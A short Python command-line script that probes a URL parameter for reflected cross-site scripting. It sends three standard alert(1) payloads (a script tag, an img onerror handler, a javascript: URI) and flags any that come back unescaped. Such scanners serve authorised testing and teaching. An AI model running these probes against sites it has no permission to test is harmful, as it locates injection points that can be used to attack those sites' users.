#!/usr/bin/env python3
import requests
import sys

def scan_xss(url, param):
    payloads = ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "javascript:alert(1)"]
    for payload in payloads:
        test_url = f"{url}?{param}={payload}"
        try:
            r = requests.get(test_url, timeout=5)
            if payload in r.text:
                print(f"[!] XSS found at {test_url}")
            else:
                print(f"[.] {test_url} no reflection")
        except:
            print(f"[-] Error")
    print("XSS scan done.")

if __name__ == "__main__":
    if len(sys.argv) != 3:
        print("Usage: python auto_xss_finder.py <url> <param>")
        sys.exit(1)
    scan_xss(sys.argv[1], sys.argv[2])
